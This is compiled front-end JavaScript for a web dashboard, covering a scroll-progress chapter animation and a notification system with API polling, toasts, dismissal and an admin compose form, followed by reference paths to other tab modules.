        const lastCh = chapters[chapters.length - 1];
        const lastBottom = lastCh.offsetTop + lastCh.offsetHeight;
        const span = Math.max(1, lastBottom - firstTop);
        chapters.forEach((ch, i) => {
            const m = markers[i];
            if (!m)
                return;
            const head = ch.querySelector('.story-chapter-head') || ch;
            const mid = head.offsetTop + head.offsetHeight / 2;
            const pct = ((mid - firstTop) / span) * 100;
            m.style.top = Math.min(90, Math.max(10, pct)) + '%';
        });
    };
    if (!reduced) {
        const io = new IntersectionObserver(entries => {
            entries.forEach(e => { if (e.isIntersecting)
                queueChapterReveal(e.target); });
        }, { threshold: 0.05, rootMargin: '0px 0px -5% 0px' });
        chapters.forEach(ch => io.observe(ch));
        chapters.forEach(ch => {
            if (ch.getBoundingClientRect().top < window.innerHeight * 0.95)
                queueChapterReveal(ch);
        });
    }
    else {
        chapters.forEach(ch => {
            ch.classList.add('is-visible', 'is-revealed', 'is-alive');
            ch.dataset.revealed = '1';
        });
        applyFunnelValues();
        applyMetricValues();
    }
    markers.forEach(btn => {
        btn.addEventListener('click', () => {
            const i = +btn.dataset.ch;
            const ch = chapters[i];
            if (ch)
                ch.scrollIntoView({ behavior: reduced ? 'auto' : 'smooth', block: 'start' });
        });
    });
    let scrollRaf = 0;
    function onScroll() {
        if (scrollRaf)
            return;
        scrollRaf = requestAnimationFrame(() => {
            scrollRaf = 0;
            if (!fill)
                return;
            const first = chapters[0];
            const last = chapters[chapters.length - 1];
            const start = first.offsetTop;
            const end = last.offsetTop + last.offsetHeight;
            const anchor = getScrollAnchor();
            const prog = Math.min(1, Math.max(0, (anchor - start) / Math.max(1, end - start)));
            fill.style.height = (prog * 100) + '%';
            const activeIdx = getActiveChapterIndex();
            markers.forEach((m, i) => {
                m.classList.toggle('active', i === activeIdx);
                m.classList.toggle('done', i < activeIdx);
            });
        });
    }
    window.addEventListener('scroll', onScroll, { passive: true });
    window.addEventListener('resize', () => { layoutStoryMarkers(); onScroll(); });
    layoutStoryMarkers();
    onScroll();
})();
// @ts-nocheck
// ─── NOTIFICATIONS ────────────────────────────────────────────────────────────
(function () {
    let _notifOpen = false;
    let _composeOpen = false;
    let _notifPollTimer = null;
    let _lastSeenIds = new Set();
    let _firstPoll = true;
    const NOTIF_COLORS = {
        info: '#8ab4f8',
        warning: '#f0c878',
        urgent: '#e05050',
        success: '#6ecf6e'
    };
    const NOTIF_ICONS = {
        info: '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"><circle cx="12" cy="12" r="10"/><line x1="12" y1="16" x2="12" y2="12"/><line x1="12" y1="8" x2="12.01" y2="8"/></svg>',
        warning: '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"><path d="M10.29 3.86L1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z"/><line x1="12" y1="9" x2="12" y2="13"/><line x1="12" y1="17" x2="12.01" y2="17"/></svg>',
        urgent: '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"><polygon points="7.86 2 16.14 2 22 7.86 22 16.14 16.14 22 7.86 22 2 16.14 2 7.86 7.86 2"/><line x1="12" y1="8" x2="12" y2="12"/><line x1="12" y1="16" x2="12.01" y2="16"/></svg>',
        success: '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"><path d="M22 11.08V12a10 10 0 1 1-5.93-9.14"/><polyline points="22 4 12 14.01 9 11.01"/></svg>',
    };
    function notifAutoTitle(n) {
        if (n.title)
            return n.title;
        const tag = (n.auto_tag || '');
        if (tag.includes('sub_expiry')) {
            if (tag.endsWith('_1d'))
                return t('notif_sub_expire_1');
            if (tag.endsWith('_2d'))
                return t('notif_sub_expire_2');
            if (tag.endsWith('_3d'))
                return t('notif_sub_expire_3');
        }
        return '';
    }
    function notifAutoBody(n) {
        if (n.body)
            return n.body;
        return '';
    }
    function timeAgo(dateStr) {
        const d = new Date(dateStr + 'Z');
        const diff = Math.max(0, Math.floor((Date.now() - d.getTime()) / 1000));
        if (diff < 60)
            return t('notif_ago_now');
        if (diff < 3600)
            return t('notif_ago_min', { n: Math.floor(diff / 60) });
        if (diff < 86400)
            return t('notif_ago_hour', { n: Math.floor(diff / 3600) });
        return t('notif_ago_day', { n: Math.floor(diff / 86400) });
    }
    function notifColor(n) {
        if (n.color)
            return n.color;
        return NOTIF_COLORS[n.kind] || NOTIF_COLORS.info;
    }
    function renderNotifList(items) {
        const el = document.getElementById('notifList');
        if (!el)
            return;
        if (!items.length) {
            el.innerHTML = `<div class="notif-empty">
        <svg width="28" height="28" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.2" stroke-linecap="round" opacity=".25"><path d="M18 8A6 6 0 0 0 6 8c0 7-3 9-3 9h18s-3-2-3-9"/><path d="M13.73 21a2 2 0 0 1-3.46 0"/></svg>
        <span>${escHtml(t('notif_empty'))}</span>
      </div>`;
            return;
        }
        el.innerHTML = items.map((n, i) => {
            const color = notifColor(n);
            const unread = !n.read_at;
            const title = notifAutoTitle(n);
            const body = notifAutoBody(n);
            const kindLabel = t('notif_kind_' + (n.kind || 'info'));
            const displayTitle = title || kindLabel;
            return `<div class="notif-item${unread ? ' is-unread' : ''}" data-id="${n.id}" style="--notif-color:${escHtml(color)};animation-delay:${i * 30}ms">
        <div class="notif-item-stripe"></div>
        <div class="notif-item-dot"></div>
        <div class="notif-item-content">
          <div class="notif-item-title">${escHtml(displayTitle)}</div>
          ${body ? `<div class="notif-item-body">${escHtml(body)}</div>` : ''}
          <div class="notif-item-meta">
            <span class="notif-item-time">${timeAgo(n.created_at)}</span>
            <span class="notif-item-kind">${escHtml(kindLabel)}</span>
          </div>
        </div>
        ${unread ? `<button class="notif-item-dismiss" data-dismiss="${n.id}" title="✓">
          <svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>
        </button>` : ''}
      </div>`;
        }).join('');
        el.querySelectorAll('.notif-item-dismiss').forEach(btn => {
            btn.addEventListener('click', e => {
                e.stopPropagation();
                const item = btn.closest('.notif-item');
                if (item) {
                    item.style.transition = 'opacity .2s, transform .2s';
                    item.style.opacity = '0';
                    item.style.transform = 'translateX(12px)';
                    setTimeout(() => dismissNotif(+btn.dataset.dismiss), 200);
                }
                else {
                    dismissNotif(+btn.dataset.dismiss);
                }
            });
        });
    }
    function updateBadge(count) {
        const badge = document.getElementById('notifBadge');
        const bell = document.getElementById('notifBell');
        if (!badge)
            return;
        badge.textContent = count > 99 ? '99+' : String(count);
        badge.hidden = count < 1;
        if (bell)
            bell.classList.toggle('has-unread', count > 0);
    }
    async function loadNotifs() {
        try {
            const res = await fetch(STATS_API + '?action=notif_list', FETCH_OPTS);
            const d = await res.json();
            if (d.ok) {
                const items = d.items || [];
                renderNotifList(items);
                updateBadge(d.unread || 0);
                checkForNewToasts(items);
            }
        }
        catch (e) { }
    }
    async function pollNotifCount() {
        try {
            const res = await fetch(STATS_API + '?action=notif_list', FETCH_OPTS);
            const d = await res.json();
            if (d.ok) {
                updateBadge(d.unread || 0);
                checkForNewToasts(d.items || []);
                if (_notifOpen)
                    renderNotifList(d.items || []);
            }
        }
        catch (e) { }
    }
    // ── Toasts ──
    function checkForNewToasts(items) {
        const unread = items.filter(n => !n.read_at);
        if (_firstPoll) {
            _firstPoll = false;
            unread.forEach(n => _lastSeenIds.add(String(n.id)));
            if (unread.length > 0) {
                showToast(unread[0]);
            }
            return;
        }
        const fresh = unread.filter(n => !_lastSeenIds.has(String(n.id)));
        unread.forEach(n => _lastSeenIds.add(String(n.id)));
        fresh.forEach((n, i) => {
            setTimeout(() => showToast(n), i * 400);
        });
    }
    function showToast(n) {
        if (_notifOpen)
            return;
        const container = document.getElementById('notifToasts');
        if (!container)
            return;
        const color = notifColor(n);
        const kind = n.kind || 'info';
        const title = notifAutoTitle(n) || t('notif_kind_' + kind);
        const body = notifAutoBody(n);
        const el = document.createElement('div');
        el.className = 'notif-toast';
        el.style.setProperty('--toast-color', color);
        el.innerHTML = `
      <div class="notif-toast-dot"></div>
      <span class="notif-toast-title">${escHtml(title)}</span>
      ${body ? `<span class="notif-toast-sep"></span><span class="notif-toast-text">${escHtml(body)}</span>` : ''}
      <button class="notif-toast-close">
        <svg width="8" height="8" viewBox="0 0 12 12"><path d="M3 3l6 6M9 3L3 9" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round"/></svg>
      </button>
      <div class="notif-toast-progress"></div>
    `;
        const dismiss = () => {
            if (el._dismissed)
                return;
            el._dismissed = true;
            el.classList.add('is-out');
            setTimeout(() => el.remove(), 300);
        };
        el.querySelector('.notif-toast-close').addEventListener('click', e => {
            e.stopPropagation();
            dismiss();
        });
        el.addEventListener('click', () => {
            dismiss();
            setNotifOpen(true);
        });
        container.appendChild(el);
        setTimeout(dismiss, 5000);
        if (container.children.length > 3) {
            container.firstElementChild?.remove();
        }
    }
    async function dismissNotif(id) {
        const fd = new FormData();
        fd.append('action', 'notif_dismiss');
        fd.append('id', String(id));
        try {
            const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
            const d = await res.json();
            if (d.ok) {
                updateBadge(d.unread || 0);
                loadNotifs();
            }
        }
        catch (e) { }
    }
    async function dismissAll() {
        const fd = new FormData();
        fd.append('action', 'notif_dismiss_all');
        try {
            const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
            const d = await res.json();
            if (d.ok) {
                updateBadge(0);
                loadNotifs();
            }
        }
        catch (e) { }
    }
    async function sendNotif() {
        const btn = document.getElementById('notifSendBtn');
        const kind = document.getElementById('notifSendKind')?.value || 'info';
        const target = +(document.getElementById('notifSendTarget')?.value || 0);
        const title = document.getElementById('notifSendTitle')?.value.trim() || '';
        const body = document.getElementById('notifSendBody')?.value.trim() || '';
        if (!title && !body)
            return;
        if (btn) {
            btn.style.opacity = '.5';
            btn.style.pointerEvents = 'none';
        }
        const colors = { info: '#8ab4f8', warning: '#f0c878', urgent: '#e05050', success: '#6ecf6e' };
        const fd = new FormData();
        fd.append('action', 'notif_send');
        fd.append('kind', kind);
        fd.append('target_tg_id', String(target));
        fd.append('title', title);
        fd.append('body', body);
        fd.append('color', colors[kind] || '');
        try {
            const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
            const d = await res.json();
            if (d.ok) {
                const ti = document.getElementById('notifSendTitle');
                const bi = document.getElementById('notifSendBody');
                if (ti)
                    ti.value = '';
                if (bi)
                    bi.value = '';
                setComposeOpen(false);
                loadNotifs();
            }
        }
        catch (e) { }
        if (btn) {
            btn.style.opacity = '';
            btn.style.pointerEvents = '';
        }
    }
    function setComposeOpen(open) {
        _composeOpen = !!open;
        const compose = document.getElementById('notifCompose');
        const toggle = document.getElementById('notifComposeToggle');
        if (compose)
            compose.classList.toggle('is-open', !!open);
        if (toggle)
            toggle.classList.toggle('is-active', !!open);
    }
    function positionNotifPop(pop, bell) {
        if (!pop || !bell)
            return;
        const r = bell.getBoundingClientRect();
        const pw = Math.min(340, window.innerWidth * 0.88);
        let left = r.right - pw;
        if (left < 8)
            left = 8;
        if (left + pw > window.innerWidth - 8)
            left = window.innerWidth - pw - 8;
        const top = r.bottom + 10;
        const maxH = window.innerHeight - top - 12;
        pop.style.top = top + 'px';
        pop.style.left = left + 'px';
        pop.style.maxHeight = Math.min(460, maxH) + 'px';
    }
    function setNotifOpen(open) {
        const pop = document.getElementById('notifPop');
        const bell = document.getElementById('notifBell');
        if (!pop)
            return;
        _notifOpen = !!open;
        pop.hidden = !open;
        if (bell)
            bell.classList.toggle('is-active', !!open);
        if (open) {
            positionNotifPop(pop, bell);
            loadNotifs();
            populateTargetSelect();
        }
        else {
            setComposeOpen(false);
        }
    }
    function populateTargetSelect() {
        const sel = document.getElementById('notifSendTarget');
        if (!sel || !IS_ADMIN)
            return;
        const users = window._lastUsers || [];
        const currentOpts = sel.options.length;
        if (currentOpts > 1 + users.length)
            return;
        while (sel.options.length > 1)
            sel.remove(1);
        users.forEach(u => {
            const opt = document.createElement('option');
            opt.value = String(u.tg_id);
            opt.textContent = u.username || u.label || String(u.tg_id);
            sel.appendChild(opt);
        });
    }
    function bindNotifs() {
        const bell = document.getElementById('notifBell');
        const markAll = document.getElementById('notifMarkAll');
        const sendBtn = document.getElementById('notifSendBtn');
        const composeToggle = document.getElementById('notifComposeToggle');
        if (bell && !bell.dataset.bound) {
            bell.dataset.bound = '1';
            bell.addEventListener('click', e => {
                e.stopPropagation();
                setNotifOpen(!_notifOpen);
            });
        }
        if (markAll && !markAll.dataset.bound) {
            markAll.dataset.bound = '1';
            markAll.addEventListener('click', e => {
                e.stopPropagation();
                dismissAll();
            });
        }
        if (sendBtn && !sendBtn.dataset.bound) {
            sendBtn.dataset.bound = '1';
            sendBtn.addEventListener('click', e => {
                e.stopPropagation();
                sendNotif();
            });
        }
        if (composeToggle && !composeToggle.dataset.bound) {
            composeToggle.dataset.bound = '1';
            composeToggle.addEventListener('click', e => {
                e.stopPropagation();
                setComposeOpen(!_composeOpen);
            });
        }
        document.addEventListener('click', e => {
            if (_notifOpen && !e.target.closest('#notifWrap')) {
                setNotifOpen(false);
            }
        });
        window.addEventListener('resize', () => {
            if (_notifOpen) {
                const pop = document.getElementById('notifPop');
                const bell = document.getElementById('notifBell');
                positionNotifPop(pop, bell);
            }
        });
        window.addEventListener('scroll', () => {
            if (_notifOpen) {
                const pop = document.getElementById('notifPop');
                const bell = document.getElementById('notifBell');
                positionNotifPop(pop, bell);
            }
        }, true);
        pollNotifCount();
        _notifPollTimer = setInterval(pollNotifCount, 60000);
    }
    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', bindNotifs);
    }
    else {
        bindNotifs();
    }
})();
/// <reference path="./globals.d.ts" />
/// <reference path="./tabs/settings.ts" />
/// <reference path="./lib/util.ts" />
/// <reference path="./tabs/stats.ts" />
/// <reference path="./tabs/scan.ts" />
/// <reference path="./tabs/crypt.ts" />
/// <reference path="./tabs/shell.ts" />
/// <reference path="./tabs/users.ts" />
/// <reference path="./tabs/bots.ts" />
/// <reference path="./tabs/home.ts" />
/// <reference path="./tabs/streams.ts" />
/// <reference path="./tabs/upload.ts" />
/// <reference path="./tabs/templates.ts" />
/// <reference path="./lib/toasts.ts" />
